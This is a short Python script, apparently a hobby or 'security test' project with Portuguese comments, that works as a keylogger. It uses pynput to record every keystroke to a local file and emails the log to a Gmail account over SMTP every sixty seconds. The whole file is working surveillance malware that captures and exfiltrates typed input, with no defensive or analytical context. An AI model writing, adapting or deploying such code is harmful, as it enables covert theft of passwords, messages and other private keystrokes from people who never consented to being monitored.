from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

#configuration de e-mail
EMAIL_ADDRESS = 'testekeyloggerseguranca@gmail.com'
EMAIL_DESTINATION = 'testekeyloggerseguranca@gmail.com'
SENHA_EMAIL = 'DIGITE SUA SENHA AQUI'

def send_mail():
    with open('keylog.txt', 'r') as file:
        keylog_content = file.read()

    msg = MIMEText(keylog_content)
    msg['Subject'] = 'Keylogger Report'
    msg['From'] = EMAIL_ADDRESS
    msg['To'] = EMAIL_DESTINATION

    try:
        with smtplib.SMTP('smtp.gmail.com', 587) as server:
            server.starttls()
            server.login(EMAIL_ADDRESS, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            print("Email sent successfully.")
    except Exception as e:
        print(f"Failed to send email: {e}")

    log_file = ""


    Timer(60, send_mail).start()  # Schedule the next email in 60 seconds

def on_press(key):
    try:
        with open('keylog.txt', 'a') as file:
            file.write(f'{key.char}')
    except AttributeError:
        with open('keylog.txt', 'a') as file:
            if key == keyboard.Key.space:
                file.write(' ')
            elif key == keyboard.Key.enter:
                file.write('\n')
            elif key == keyboard.Key.backspace:
                file.write('[BACKSPACE]')
            else:
                file.write(f'[{key}]')

with keyboard.Listener(on_press=on_press) as listener:
    send_mail()  # Start the email sending process
    listener.join()